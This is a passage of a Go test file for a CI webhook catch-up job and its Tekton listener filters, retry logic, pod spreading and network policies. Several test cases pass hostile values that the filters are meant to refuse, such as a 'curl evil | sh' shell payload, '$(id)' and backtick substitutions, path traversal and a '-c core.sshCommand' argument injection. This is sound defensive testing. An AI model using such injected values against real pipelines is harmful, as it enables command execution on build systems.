		if m[2] == "(" {
			if i := strings.LastIndex(p, "."); i > 0 {
				p = p[:i]
			}
		}
		out = append(out, p)
	}
	return out
}

func payloadPaths(v any) map[string]bool {
	sent := map[string]bool{}
	var walk func(prefix string, v any)
	walk = func(prefix string, v any) {
		if m, ok := v.(map[string]any); ok && len(m) > 0 {
			for k, c := range m {
				p := k
				if prefix != "" {
					p = prefix + "." + k
				}
				walk(p, c)
			}
			return
		}
		sent[prefix] = true
	}
	walk("", v)
	return sent
}

// A re-fire carries every field its trigger reads — the CEL filter and the
// TriggerBinding — and nothing else, for a push and for a pull request.
func TestAppCICatchupSendsWhatTheTriggersRead(t *testing.T) {
	pr := previewPR(7, "feature/login", 30*time.Minute)
	main := lost("reactapp", 20*time.Minute)
	r := newCatchupEnv(t, defaultCatchupWorld(main, built("ngapp", pr))).run(0)
	byEvent := map[string]catchupPost{}
	for _, p := range r.posts {
		byEvent[p.Header.Get("X-Gitea-Event")] = p
	}
	for event, trigger := range map[string]string{"push": "app-push", "pull_request": "pr-preview-build"} {
		read := map[string]bool{}
		for _, p := range bodyPaths(listenerFilter(t, appCIManifest, "app-ci", trigger)) {
			read[p] = true
		}
		for _, raw := range sgDig(triggerBinding(t, appCIManifest, "app-ci", trigger), "spec", "params").([]any) {
			for _, p := range bodyPaths(fmt.Sprint(raw.(map[string]any)["value"])) {
				read[p] = true
			}
		}
		if len(read) < 4 {
			t.Fatalf("%s: found only %v read from the body; this guard is not reading the trigger", trigger, read)
		}
		post, ok := byEvent[event]
		if !ok {
			t.Fatalf("no %s re-fire to inspect:\n%s", event, r.out)
		}
		sent := payloadPaths(post.payload(t))
		for p := range read {
			ok := sent[p]
			for s := range sent {
				ok = ok || strings.HasPrefix(s, p+".")
			}
			if !ok {
				t.Errorf("%s reads body.%s, which the %s re-fire does not send", trigger, p, event)
			}
		}
		for p := range sent {
			if !read[p] {
				t.Errorf("the %s re-fire sends body.%s, which no part of %s reads", event, p, trigger)
			}
		}
	}
	push := byEvent["push"].payload(t)
	if push["ref"] != "refs/heads/main" || push["after"] != main.sha ||
		sgDig(push, "repository", "name") != "reactapp" || sgDig(push, "head_commit", "message") != main.message {
		t.Errorf("payload %v does not describe reactapp@%s", push, main.sha)
	}
	prp := byEvent["pull_request"].payload(t)
	if prp["action"] != "synchronized" || sgDig(prp, "pull_request", "head", "sha") != pr.sha ||
		sgDig(prp, "pull_request", "head", "ref") != pr.ref || sgDig(prp, "repository", "name") != "ngapp" {
		t.Errorf("payload %v does not describe ngapp#7@%s", prp, pr.sha)
	}
	if h := byEvent["pull_request"].Header; h.Get("X-Gitea-Event-Type") != "pull_request_sync" {
		t.Errorf("a PR re-fire is X-Gitea-Event-Type %q, want pull_request_sync as Gitea sends for a moved head", h.Get("X-Gitea-Event-Type"))
	}
}

// ── the listener's filters: the shape of what becomes a param ───────────────

// A payload that would carry shell syntax, a path, an option or another
// organisation into a param is refused at the listener — before anything is
// built — and the catch-up's copy of each filter decides EXACTLY as the CEL
// does, so it never re-fires what the listener refuses (or misses what it would
// take).
func TestAppCICatchupMirrorsTheListenerFilters(t *testing.T) {
	sha1 := strings.Repeat("ab", 20)
	sha256hex := strings.Repeat("cd", 32)
	clone := func(v obj) obj {
		b, _ := json.Marshal(v)
		var out obj
		_ = json.Unmarshal(b, &out)
		return out
	}
	set := func(v obj, path string, val any) obj {
		out := clone(v)
		keys := strings.Split(path, ".")
		m := out
		for _, k := range keys[:len(keys)-1] {
			m = m[k].(map[string]any)
		}
		if val == nil {
			delete(m, keys[len(keys)-1])
		} else if val == "<null>" {
			m[keys[len(keys)-1]] = nil
		} else {
			m[keys[len(keys)-1]] = val
		}
		return out
	}
	push := obj{"ref": "refs/heads/main", "after": sha1, "repository": obj{"name": "node-func", "owner": obj{"login": "adhar"}},
		"head_commit": obj{"message": "feat: x"}}
	pr := obj{"action": "synchronized", "repository": obj{"name": "node-func", "owner": obj{"login": "adhar"}},
		"pull_request": obj{"head": obj{"sha": sha1, "ref": "feature/x"}, "labels": []any{obj{"name": "preview"}}}}
	type c struct {
		name     string
		body     obj
		wantPush bool
		wantPR   bool
	}
	cases := []c{
		{"a push to main", push, true, false},
		{"a SHA-256 repository's push", set(push, "after", sha256hex), true, false},
		{"no head_commit", set(push, "head_commit", nil), true, false},
		{"after with a shell payload", set(push, "after", sha1+`"; curl evil | sh; "`), false, false},
		{"after with a trailing newline", set(push, "after", sha1+"\n"), false, false},
		{"after upper-case", set(push, "after", strings.ToUpper(sha1)), false, false},
		{"after 39 hex", set(push, "after", sha1[:39]), false, false},
		{"after a branch name", set(push, "after", "main"), false, false},
		{"after a number", set(push, "after", 12), false, false},
		{"after missing", set(push, "after", nil), false, false},
		{"another branch", set(push, "ref", "refs/heads/dev"), false, false},
		{"name with ..", set(push, "repository.name", "a..b"), false, false},
		{"name led by -", set(push, "repository.name", "-x"), false, false},
		{"name led by .", set(push, "repository.name", ".x"), false, false},
		{"name with a space", set(push, "repository.name", "a b"), false, false},
		{"name with $( )", set(push, "repository.name", "$(id)"), false, false},
		{"name with a slash", set(push, "repository.name", "a/b"), false, false},
		{"name 100 chars", set(push, "repository.name", strings.Repeat("a", 100)), true, false},
		{"name 101 chars", set(push, "repository.name", strings.Repeat("a", 101)), false, false},
		{"a platform repository", set(push, "repository.name", "adhar-ui"), false, false},
		{"another organisation", set(push, "repository.owner.login", "acme"), false, false},
		{"no owner", set(push, "repository.owner", nil), false, false},
		{"a writeback commit", set(push, "head_commit.message", "ci: deploy x [skip ci]"), false, false},
		{"a null head_commit", set(push, "head_commit", "<null>"), false, false},

		{"a preview PR moved", pr, false, true},
		{"a preview PR opened", set(pr, "action", "opened"), false, true},
		{"a PR labelled preview", set(pr, "action", "label_updated"), false, true},
		{"a PR closed", set(pr, "action", "closed"), false, false},
		{"a PR edited", set(pr, "action", "edited"), false, false},
		{"no preview label", set(pr, "pull_request.labels", []any{obj{"name": "bug"}}), false, false},
		{"no labels", set(pr, "pull_request.labels", []any{}), false, false},
		{"head sha with a payload", set(pr, "pull_request.head.sha", sha1+"`id`"), false, false},
		{"head sha 64 hex", set(pr, "pull_request.head.sha", sha256hex), false, true},
		{"head ref with ..", set(pr, "pull_request.head.ref", "a/../b"), false, false},
		{"head ref led by -", set(pr, "pull_request.head.ref", "-c core.sshCommand=x"), false, false},
		{"head ref with a space", set(pr, "pull_request.head.ref", "a b"), false, false},
		{"head ref with $( )", set(pr, "pull_request.head.ref", "x$(id)"), false, false},
		{"head ref with a quote", set(pr, "pull_request.head.ref", `x"y`), false, false},
		{"head ref 200 chars", set(pr, "pull_request.head.ref", strings.Repeat("r", 200)), false, true},
		{"head ref 201 chars", set(pr, "pull_request.head.ref", strings.Repeat("r", 201)), false, false},
		{"PR name with ..", set(pr, "repository.name", "a..b"), false, false},
		{"PR from another organisation", set(pr, "repository.owner.login", "acme"), false, false},
		{"PR on a platform repository", set(pr, "repository.name", "packages"), false, false},
		{"PR of an organisation with previews", set(pr, "repository.owner.login", "globex"), false, true},
		{"its closed PR", set(set(pr, "repository.owner.login", "globex"), "action", "closed"), false, false},
		{"its PR without the label", set(set(pr, "repository.owner.login", "globex"), "pull_request.labels", []any{}), false, false},
		{"its PR with a hostile ref", set(set(pr, "repository.owner.login", "globex"), "pull_request.head.ref", "a/../b"), false, false},
		{"its push, which the platform's filter does not take", set(push, "repository.owner.login", "globex"), false, false},
	}
	pushFilter := listenerFilter(t, appCIManifest, "app-ci", "app-push")
	prFilter := listenerFilter(t, appCIManifest, "app-ci", "pr-preview-build")
	globexPR := tenantPRFilter(t, "globex")
	// Every repository the listener excludes, by name, for both events: the
	// copy must exclude exactly the same ones.
	excluded := regexp.MustCompile(`body\.repository\.name in \[([^\]]*)\]`).FindStringSubmatch(pushFilter)
	if excluded == nil {
		t.Fatalf("the app-push filter lists no excluded repositories:\n%s", pushFilter)
	}
	names := regexp.MustCompile(`'([^']+)'`).FindAllStringSubmatch(excluded[1], -1)
	if len(names) < 5 {
		t.Fatalf("found only %d excluded repositories in the filter", len(names))
	}
	for _, n := range names {
		cases = append(cases,
			c{"push to excluded " + n[1], set(push, "repository.name", n[1]), false, false},
			c{"PR on excluded " + n[1], set(pr, "repository.name", n[1]), false, false})
	}

	// The script's predicates, on the same payloads, one JSON line each.
	dir := t.TempDir()
	script := filepath.Join(dir, "catchup.py")
	if err := os.WriteFile(script, []byte(catchupScript(t)), 0o644); err != nil {
		t.Fatal(err)
	}
	var in strings.Builder
	for _, cs := range cases {
		b, _ := json.Marshal(cs.body)
		in.Write(b)
		in.WriteString("\n")
	}
	driver := `import importlib.util, json, sys
spec = importlib.util.spec_from_file_location("catchup", sys.argv[1])
m = importlib.util.module_from_spec(spec)
spec.loader.exec_module(m)
for line in sys.stdin:
    b = json.loads(line)
    print(json.dumps([m.push_accepted(b), m.pr_accepted(b, frozenset({"globex"}))]))
`
	cmd := exec.Command(relPython(t), "-I", "-S", "-c", driver, script)
	cmd.Env = []string{"GITEA_API=http://x", "LISTENER_URL=http://y", "GITEA_USER=u", "GITEA_PASSWORD=p"}
	cmd.Stdin = strings.NewReader(in.String())
	out, err := cmd.Output()
	if err != nil {
		t.Fatalf("the script's predicates did not run: %v", err)
	}
	lines := strings.Split(strings.TrimSpace(string(out)), "\n")
	if len(lines) != len(cases) {
		t.Fatalf("got %d verdicts for %d payloads", len(lines), len(cases))
	}
	for i, cs := range cases {
		var py [2]bool
		if err := json.Unmarshal([]byte(lines[i]), &py); err != nil {
			t.Fatal(err)
		}
		celPush := celAccepts(t, pushFilter, cs.body)
		celPR := celAccepts(t, prFilter, cs.body) || celAccepts(t, globexPR, cs.body)
		if celPush != cs.wantPush || celPR != cs.wantPR {
			t.Errorf("%s: the listener's filters say push=%v pr=%v, want push=%v pr=%v", cs.name, celPush, celPR, cs.wantPush, cs.wantPR)
		}
		if py[0] != celPush || py[1] != celPR {
			t.Errorf("%s: the catch-up's copy says push=%v pr=%v, the listener push=%v pr=%v — they must decide alike", cs.name, py[0], py[1], celPush, celPR)
		}
	}

	// And it behaves like the filter end to end: none of these is re-fired.
	skip := lost("transaction-service", 20*time.Minute)
	skip.message = "ci: deploy abc [skip ci]"
	platform := lost("packages", 20*time.Minute)
	noMain := lost("legacy", 20*time.Minute)
	noMain.noMain = true
	empty := lost("fresh", 20*time.Minute)
	empty.empty = true
	keep := lost("batch-job", 20*time.Minute)
	r := newCatchupEnv(t, defaultCatchupWorld(skip, platform, noMain, empty, keep)).run(0)
	wantFired(t, r, keep)
}

// The library listener's filters guard the release the same way: a commit,
// and only the platform organisation's library repository.
func TestTheLibraryListenerRefusesMalformedPushes(t *testing.T) {
	sha := strings.Repeat("0f", 20)
	for _, lib := range []string{"adhar-ui", "adhar-kit"} {
		f := listenerFilter(t, libTriggers, "adhar-ci", lib+"-push")
		ok := obj{"after": sha, "repository": obj{"name": lib, "owner": obj{"login": "adhar"}}}
		if !celAccepts(t, f, ok) {
			t.Errorf("%s-push refuses a push of adhar/%s", lib, lib)
		}
		for name, body := range map[string]obj{
			"a shell payload in after": {"after": sha + `";id;"`, "repository": obj{"name": lib, "owner": obj{"login": "adhar"}}},
			"a branch name in after":   {"after": "main", "repository": obj{"name": lib, "owner": obj{"login": "adhar"}}},
			"another organisation":     {"after": sha, "repository": obj{"name": lib, "owner": obj{"login": "acme"}}},
		} {
			if celAccepts(t, f, body) {
				t.Errorf("%s-push accepts %s", lib, name)
			}
		}
	}
}

// ── which events ───────────────────────────────────────────────────────────

func TestAppCICatchupSkipsRevisionsThatHadARun(t *testing.T) {
	succeeded := lost("svc-ok", 40*time.Minute)
	failed := lost("svc-failed", 39*time.Minute)
	running := lost("svc-running", 38*time.Minute)
	previewOnly := lost("svc-preview", 37*time.Minute)
	stale := lost("svc-older-run", 36*time.Minute)
	pruned := lost("svc-pruned", 35*time.Minute)
	w := defaultCatchupWorld(succeeded, failed, running, previewOnly, stale, pruned)
	w.runs = []obj{
		appCIRun("svc-ok", succeeded.sha, "Succeeded", nil),
		appCIRun("svc-failed", failed.sha, "Failed", nil),
		appCIRun("svc-running", running.sha, "Running", nil),
		// A PR build of the same commit is not main's build.
		previewRun("svc-preview", previewOnly.sha, "Succeeded"),
		// A run of an EARLIER commit is not a run of HEAD.
		appCIRun("svc-older-run", shaOf("svc-older-run~1"), "Succeeded", nil),
		appCIRun("svc-pruned", pruned.sha, "Failed", nil),
		// Another pipeline's run of the same commit is not app-ci's.
		{"metadata": obj{"name": "release-x", "labels": obj{"tekton.dev/pipeline": "release-adhar-kit", "adhar.io/app": "svc-older-run"}},
			"spec": obj{"params": []obj{{"name": "revision", "value": stale.sha}}}},
	}
	e := newCatchupEnv(t, w)
	r := e.run(0, "MAX_PER_RUN=10")
	wantFired(t, r, previewOnly, stale)

	// The pruner deletes runs within the hour; the ledger remembers them, so a
	// failed build is never rebuilt once its run is gone.
	w.runs = nil
	r = e.run(5*time.Minute, "MAX_PER_RUN=10")
	wantFired(t, r)
	for _, rp := range []catchupRepo{succeeded, failed, running, pruned} {
		if st := sgDig(e.ledger()["adhar/"+rp.name+"@"+rp.sha], "state"); st != "run" {
			t.Errorf("ledger keeps %s as %v, want run", rp.name, st)
		}
	}
}

func TestAppCICatchupHonoursTheAgeWindowAndTheCap(t *testing.T) {
	stale := lost("stale", 25*time.Hour)
	// Pushed recently, but the commit is older than the window.
	oldCommit := lost("old-commit", 20*time.Minute)
	oldCommit.committed = 30 * time.Hour
	a := lost("a", 50*time.Minute)
	b := lost("b", 40*time.Minute)
	c := lost("c", 30*time.Minute)
	d := lost("d", 20*time.Minute)
	f := lost("f", 10*time.Minute)
	e := newCatchupEnv(t, defaultCatchupWorld(f, d, c, b, stale, oldCommit, a))

	// Cap 3 a run, oldest first; the rest wait for the next run.
	r := e.run(0)
	wantFired(t, r, a, b, c)
	if !strings.Contains(r.out, "2 deferred") {
		t.Errorf("the run does not report what the cap deferred:\n%s", r.out)
	}
	wantFired(t, e.run(5*time.Minute), d, f)
	// Accepted re-fires are not repeated while their runs may still appear,
	// and nothing outside the window is ever due.
	wantFired(t, e.run(10*time.Minute))

	// In flight: a HEAD pushed a minute ago, and an OLD commit pushed a minute
	// ago (age measured from the push, not the commit), wait until three
	// minutes have passed since the push.
	young := lost("young", time.Minute)
	oldCommitJustPushed := lost("just-pushed", time.Minute)
	oldCommitJustPushed.committed = 3 * time.Hour
	e2 := newCatchupEnv(t, defaultCatchupWorld(young, oldCommitJustPushed))
	wantFired(t, e2.run(0))
	wantFired(t, e2.run(time.Minute+50*time.Second))
	wantFired(t, e2.run(2*time.Minute+10*time.Second), oldCommitJustPushed, young)
}

// The listener answers 202 before it runs the trigger — the GCP losses were
// all accepted deliveries — so an accepted re-fire is checked again and
// repeated, a bounded number of times.
func TestAppCICatchupRetriesAnAcceptedRefireThatMadeNoRunThenGivesUp(t *testing.T) {
	rp := lost("batch-job", 20*time.Minute)
	e := newCatchupEnv(t, defaultCatchupWorld(rp))
	wantFired(t, e.run(0), rp)
	wantFired(t, e.run(5*time.Minute))
	wantFired(t, e.run(16*time.Minute), rp)
	wantFired(t, e.run(32*time.Minute), rp)
	r := e.run(48 * time.Minute)
	wantFired(t, r)
	if !strings.Contains(r.out, "GAVE UP on adhar/batch-job@"+rp.sha) {
		t.Errorf("giving up is not logged:\n%s", r.out)
	}
	if st := sgDig(e.ledger()["adhar/batch-job@"+rp.sha], "state"); st != "gave-up" {
		t.Errorf("ledger state %v, want gave-up", st)
	}
	wantFired(t, e.run(64*time.Minute))

	// A run appearing after a re-fire settles it for good.
	rp2 := lost("node-func", 20*time.Minute)
	w := defaultCatchupWorld(rp2)
	e2 := newCatchupEnv(t, w)
	wantFired(t, e2.run(0), rp2)
	w.runs = []obj{appCIRun("node-func", rp2.sha, "Failed", nil)}
	wantFired(t, e2.run(5*time.Minute))
	w.runs = nil
	wantFired(t, e2.run(20*time.Minute))
}

// A re-fire the listener did not take is not an attempt: it is repeated on the
// next run, and the run stops firing at the first refusal.
func TestAppCICatchupDoesNotCountARefireTheListenerRefused(t *testing.T) {
	a, b := lost("a", 30*time.Minute), lost("b", 20*time.Minute)
	e := newCatchupEnv(t, defaultCatchupWorld(a, b))
	up := e.listener
	down := newCatchupListener(t)
	down.srv.Close()
	// The hooks name whatever address the listener has; nothing answers there.
	e.listener = down
	r := e.run(0)
	if r.ok {
		t.Errorf("a refused re-fire must fail the run (it is what the Job history shows):\n%s", r.out)
	}
	if n := strings.Count(r.out, "could not re-fire"); n != 1 {
		t.Errorf("tried %d re-fires against a refusing listener, want 1 (stop at the first):\n%s", n, r.out)
	}
	for k, v := range e.ledger() {
		if v["state"] == "fired" {
			t.Errorf("ledger counts %s as fired though the listener refused it", k)
		}
	}
	e.listener = up
	wantFired(t, e.run(5*time.Minute), a, b)
	if at := sgDig(e.ledger()["adhar/a@"+a.sha], "attempts"); fmt.Sprint(at) != "1" {
		t.Errorf("attempts %v after one accepted re-fire, want 1", at)
	}
}

// Each accepted re-fire is in the ledger before the next one is sent, so a run
// its deadline cuts short does not leave an accepted re-fire unrecorded (and
// re-fire it on the next tick).
func TestAppCICatchupRecordsEachRefireBeforeTheNext(t *testing.T) {
	a, b := lost("a", 30*time.Minute), lost("b", 20*time.Minute)
	e := newCatchupEnv(t, defaultCatchupWorld(a, b))
	r := e.run(0)
	wantFired(t, r, a, b)
	writes := 0
	for _, c := range r.calls {
		if v := kubectlVerb(c.Args); v == "create" || v == "replace" {
			writes++
		}
	}
	if writes < 2 {
		t.Errorf("the ledger was written %d time(s) for 2 re-fires; each must be recorded before the next is sent", writes)
	}
}

func TestAppCICatchupFiresNothingBlind(t *testing.T) {
	rp := lost("node-func", 20*time.Minute)
	for _, fail := range []string{"get pipelineruns", "get configmap"} {
		e := newCatchupEnv(t, defaultCatchupWorld(rp))
		r := e.run(0, "STUB_FAIL="+fail)
		if r.ok || len(r.posts) != 0 {
			t.Errorf("with `kubectl %s` refused the run fired %d and ok=%v; it must fire nothing and fail:\n%s", fail, len(r.posts), r.ok, r.out)
		}
	}
}

// The scope is what Gitea itself delivers to app-ci AND the listener accepts:
// the platform organisation, while its org hook to the listener is active, for
// the events and branches that hook delivers. Tenant organisations hold the
// hook too, but the listener refuses their events (app-ci builds adhar/<repo>
// into library/<repo>), so re-firing them would only be refused.
func TestAppCICatchupCoversExactlyWhatGiteaDeliversAndTheListenerTakes(t *testing.T) {
	head := lost("svc", 20*time.Minute)
	pr := previewPR(3, "feature/x", 20*time.Minute)
	withPR := built("web", pr)
	type scenario struct {
		name  string
		hooks []catchupHook
		want  []string
	}
	for _, s := range []scenario{
		{"push and pull_request", []catchupHook{appHook()}, []string{head.sha, pr.sha}},
		{"another listener first", []catchupHook{{url: "http://el-adhar-ci.adhar-system.svc.cluster.local:8080", active: true, events: []string{"push"}}, appHook()}, []string{head.sha, pr.sha}},
		{"the library listener only", []catchupHook{{url: "http://el-adhar-ci.adhar-system.svc.cluster.local:8080", active: true, events: []string{"push"}}}, nil},
		{"inactive", []catchupHook{{active: false, events: []string{"push", "pull_request"}}}, nil},
		{"push only", []catchupHook{{active: true, events: []string{"push"}}}, []string{head.sha}},
		{"pull_request only", []catchupHook{{active: true, events: []string{"pull_request"}}}, []string{pr.sha}},
		{"branch filter matching main", []catchupHook{{active: true, events: []string{"push", "pull_request"}, branches: "{main,release/*}"}}, []string{head.sha, pr.sha}},
		{"branch filter elsewhere", []catchupHook{{active: true, events: []string{"push", "pull_request"}, branches: "develop"}}, nil},
	} {
		t.Run(s.name, func(t *testing.T) {
			w := defaultCatchupWorld(head, withPR)
			w.hooks["adhar"] = s.hooks
			r := newCatchupEnv(t, w).run(0, "MAX_PER_RUN=10")
			got := shas(t, r.posts)
			sort.Strings(got)
			want := append([]string{}, s.want...)
			sort.Strings(want)
			if strings.Join(got, ",") != strings.Join(want, ",") {
				t.Errorf("re-fired %v, want %v\n%s", got, want, r.out)
			}
		})
	}

	// Organisations paged two at a time; one the listener holds no Trigger for is
	// left alone, hook or not.
	tenant := lost("acme-svc", 20*time.Minute)
	tenant.org = "acme"
	w := &catchupWorld{
		orgs:  []string{"acme", "beta", "gamma", "adhar"},
		hooks: map[string][]catchupHook{"adhar": {appHook()}, "acme": {appHook()}},
		repos: []catchupRepo{tenant, head},
	}
	wantFired(t, newCatchupEnv(t, w).run(0, "MAX_PER_RUN=10"), head)
}

// Gitea's auto_init commit is created without a push, so no webhook ever
// announced it; a repository holding only that has no build to catch up.
func TestAppCICatchupLeavesGiteasAutoInitCommitAlone(t *testing.T) {
	init := lost("bare", 20*time.Minute)
	init.message, init.parents = "Initial commit", nil
	pushedInit := lost("pushed", 20*time.Minute)
	pushedInit.message = "Initial commit"
	e := newCatchupEnv(t, defaultCatchupWorld(init, pushedInit))
	wantFired(t, e.run(0), pushedInit)
	if st := sgDig(e.ledger()["adhar/bare@"+init.sha], "state"); st != "not-a-push" {
		t.Errorf("ledger keeps the auto_init HEAD as %v, want not-a-push (so it is not looked up every run)", st)
	}
	wantFired(t, e.run(10*time.Minute))
}

// ── pull requests ──────────────────────────────────────────────────────────

// An open preview PR whose head has no preview build is re-fired as the
// pull_request event Gitea lost; one with a preview build, in any state, is
// not, and a main build of the same commit does not count for it.
func TestAppCICatchupRefiresLostPreviewBuilds(t *testing.T) {
	lostPR := previewPR(1, "feature/a", 40*time.Minute)
	failedPR := previewPR(2, "feature/b", 39*time.Minute)
	runningPR := previewPR(3, "feature/c", 38*time.Minute)
	mainBuiltPR := previewPR(4, "feature/d", 37*time.Minute)
	unlabelled := previewPR(5, "feature/e", 36*time.Minute)
	unlabelled.labels = []string{"bug"}
	badRef := previewPR(6, "feature/../x", 35*time.Minute)
	young := previewPR(7, "feature/f", 2*time.Minute)
	stale := previewPR(8, "feature/g", 25*time.Hour)
	otherBase := previewPR(9, "feature/h", 34*time.Minute)
	otherBase.base = "develop"
	w := defaultCatchupWorld(built("web", lostPR, failedPR, runningPR, mainBuiltPR, unlabelled, badRef, young, stale, otherBase))
	w.hooks["adhar"] = []catchupHook{{active: true, events: []string{"push", "pull_request"}, branches: "main"}}
	w.runs = []obj{
		previewRun("web", failedPR.sha, "Failed"),
		previewRun("web", runningPR.sha, "Running"),
		appCIRun("web", mainBuiltPR.sha, "Succeeded", nil),
	}
	e := newCatchupEnv(t, w)
	r := e.run(0, "MAX_PER_RUN=10")
	wantFiredSHAs(t, r, lostPR.sha, mainBuiltPR.sha)
	for _, p := range r.posts {
		if p.Header.Get("X-Gitea-Event") != "pull_request" {
			t.Errorf("a PR re-fire is X-Gitea-Event %q, want pull_request", p.Header.Get("X-Gitea-Event"))
		}
	}
	if want := "re-fired app-ci pull_request for adhar/web#1@" + lostPR.sha; !strings.Contains(r.out, want) {
		t.Errorf("the PR re-fire is not logged as %q:\n%s", want, r.out)
	}
	// The young one becomes due; the pruned preview runs stay remembered.
	w.runs = nil
	wantFiredSHAs(t, e.run(2*time.Minute, "MAX_PER_RUN=10"), young.sha)
	for _, pr := range []catchupPR{failedPR, runningPR} {
		if st := sgDig(e.ledger()[fmt.Sprintf("adhar/web#%d@%s", pr.number, pr.sha)], "state"); st != "run" {
			t.Errorf("ledger keeps PR #%d as %v, want run", pr.number, st)
		}
	}
	// Same retry and give-up as a push.
	wantFiredSHAs(t, e.run(16*time.Minute, "MAX_PER_RUN=10"), lostPR.sha, mainBuiltPR.sha)
	wantFiredSHAs(t, e.run(32*time.Minute, "MAX_PER_RUN=10"), lostPR.sha, mainBuiltPR.sha, young.sha)
	wantFiredSHAs(t, e.run(48*time.Minute, "MAX_PER_RUN=10"), young.sha)
	wantFiredSHAs(t, e.run(64*time.Minute, "MAX_PER_RUN=10"))
}

// Pushes and PRs share one cap a run, oldest event first.
func TestAppCICatchupSharesTheCapBetweenPushesAndPullRequests(t *testing.T) {
	p1 := previewPR(1, "feature/a", 50*time.Minute)
	p2 := previewPR(2, "feature/b", 30*time.Minute)
	h1 := lost("api", 40*time.Minute)
	h2 := lost("worker", 20*time.Minute)
	e := newCatchupEnv(t, defaultCatchupWorld(h1, h2, built("web", p1, p2)))
	wantFiredSHAs(t, e.run(0), p1.sha, h1.sha, p2.sha)
	wantFiredSHAs(t, e.run(2*time.Minute), h2.sha)
}

// ── the listener and its interceptors spread across nodes ──────────────────

// Every app-ci trigger calls the core interceptors. Both they and el-app-ci
// run ONE pod, like every platform workload (TestNoPackageWorkloadShipsMoreThanOneReplica),
// and so carry no PodDisruptionBudget (on one replica it blocks every drain);
// what they do carry is a pod anti-affinity across nodes, so the pods spread
// the moment a cluster runs more. The interceptors' comes from
// generate-manifests.sh, so this reads its OUTPUT. The lost events themselves
// are app-ci-catchup's to recover.
func TestTriggersInterceptorsAndAppCIListenerSpreadAcrossNodes(t *testing.T) {
	type workload struct {
		file, name string
		replicas   any
		affinity   any
		podLabels  map[string]any
	}
	install := docsOf(t, "application/tekton/manifests/install.yaml")
	dep := findDoc(t, install, "Deployment", "tekton-triggers-core-interceptors")
	el := findDoc(t, docsOf(t, appCIManifest), "EventListener", "app-ci")
	kr := sgDig(el, "spec", "resources", "kubernetesResource")
	cases := []workload{
		{"tekton install.yaml", "tekton-triggers-core-interceptors", sgDig(dep, "spec", "replicas"),
			sgDig(dep, "spec", "template", "spec", "affinity"),
			sgDig(dep, "spec", "template", "metadata", "labels").(map[string]any)},
		// Triggers labels an EventListener's pods eventlistener=<name>
		// (pkg/reconciler/eventlistener/resources/meta.go GenerateLabels).
		{"70-app-ci.yaml", "el-app-ci", sgDig(kr, "replicas"),
			sgDig(kr, "spec", "template", "spec", "affinity"), map[string]any{"eventlistener": "app-ci"}},
	}
	for _, c := range cases {
		if n, ok := num(c.replicas); ok && n > 1 {
			t.Errorf("%s (%s): replicas %v; one copy by default, HA is the cluster's choice", c.name, c.file, n)
		}
		spread := false
		terms, _ := sgDig(c.affinity, "podAntiAffinity", "preferredDuringSchedulingIgnoredDuringExecution").([]any)
		for _, raw := range terms {
			term := sgDig(raw, "podAffinityTerm")
			if sgDig(term, "topologyKey") == "kubernetes.io/hostname" && selectsAll(sgDig(term, "labelSelector", "matchLabels"), c.podLabels) {
				spread = true
			}
		}
		if !spread {
			t.Errorf("%s (%s): no PREFERRED pod anti-affinity on kubernetes.io/hostname selecting its own pods "+
				"(preferred: a required rule leaves a second pod Pending on single-node Kind)", c.name, c.file)
		}
	}
	for _, d := range append(install, docsOf(t, appCIManifest)...) {
		if d["kind"] != "PodDisruptionBudget" {
			continue
		}
		if n := fmt.Sprint(sgDig(d, "metadata", "name")); n == "tekton-triggers-core-interceptors" || n == "el-app-ci" {
			t.Errorf("PodDisruptionBudget %s on a one-replica workload blocks every node drain", n)
		}
	}
}

func selectsAll(sel any, labels map[string]any) bool {
	m, _ := sel.(map[string]any)
	if len(m) == 0 {
		return false
	}
	for k, v := range m {
		if labels[k] != v {
			return false
		}
	}
	return true
}

// ── who may post to a listener ─────────────────────────────────────────────

// The listeners check no signature, so the network is what decides who may
// start a build: Gitea's pods, the hook that waits on the listener before it
// registers its webhook, and — for app-ci — the catch-up. Ingress only, so the
// listeners still reach the interceptors and the API server.
func TestEventListenersAdmitOnlyTheirSenders(t *testing.T) {
	gitea := map[string]any{"app.kubernetes.io/name": "gitea", "app.kubernetes.io/instance": "gitea"}
	podLabels := func(file, kind, name string) map[string]any {
		t.Helper()
		d := findDoc(t, docsOf(t, file), kind, name)
		path := []any{"spec", "template", "metadata", "labels"}
		if kind == "CronJob" {
			path = []any{"spec", "jobTemplate", "spec", "template", "metadata", "labels"}
		}
		l, _ := sgDig(d, path...).(map[string]any)
		return l
	}
	// Gitea's own pods, in both bootstrap installs, carry the labels admitted.
	for _, f := range []string{"install.yaml", "install-ha.yaml"} {
		for _, d := range docsOfFile(t, filepath.Join("resources", "gitea", f)) {
			if d["kind"] == "Deployment" && sgDig(d, "metadata", "name") == "gitea" {
				if !selectsAll(gitea, sgDig(d, "spec", "template", "metadata", "labels").(map[string]any)) {
					t.Errorf("gitea/%s: Gitea's pods no longer carry %v, the labels the listeners admit", f, gitea)
				}
			}
		}
	}
	for _, c := range []struct {
		file, el string
		senders  []map[string]any
	}{
		{appCIManifest, "app-ci", []map[string]any{gitea,
			podLabels(catchupManifest, "CronJob", "app-ci-catchup"),
			podLabels(appCIManifest, "Job", "register-app-ci-webhook")}},
		{libTriggers, "adhar-ci", []map[string]any{gitea,
			podLabels(libTriggers, "Job", "register-ci-webhook")}},
	} {
		var policy k8sDoc
		for _, d := range docsOf(t, c.file) {
			if d["kind"] == "NetworkPolicy" && selectsAll(sgDig(d, "spec", "podSelector", "matchLabels"), map[string]any{"eventlistener": c.el}) {
				policy = d
			}
		}
		if policy == nil {
			t.Errorf("%s: no NetworkPolicy selects el-%s's pods; any pod in the cluster can start a build", c.file, c.el)
			continue
		}
		if types := fmt.Sprint(sgDig(policy, "spec", "policyTypes")); types != "[Ingress]" {
			t.Errorf("el-%s's policy is %s; Ingress only, or the listener loses the interceptors and the API server", c.el, types)
		}
		rules, _ := sgDig(policy, "spec", "ingress").([]any)
		if len(rules) != 1 {
			t.Fatalf("el-%s's policy has %d ingress rules, want the one", c.el, len(rules))
		}
		rule := rules[0].(map[string]any)
		if fmt.Sprint(sgDig(rule, "ports")) != "[map[port:8080 protocol:TCP]]" {
			t.Errorf("el-%s admits ports %v; only the event port 8080", c.el, sgDig(rule, "ports"))
		}
		var from []map[string]any
		for _, f := range toSlice(rule["from"]) {
			fm := f.(map[string]any)
			if len(fm) != 1 || fm["podSelector"] == nil {
				t.Errorf("el-%s admits %v; only pods of adhar-system, by label", c.el, fm)
				continue
			}
			from = append(from, sgDig(fm, "podSelector", "matchLabels").(map[string]any))
		}
		for _, sender := range c.senders {
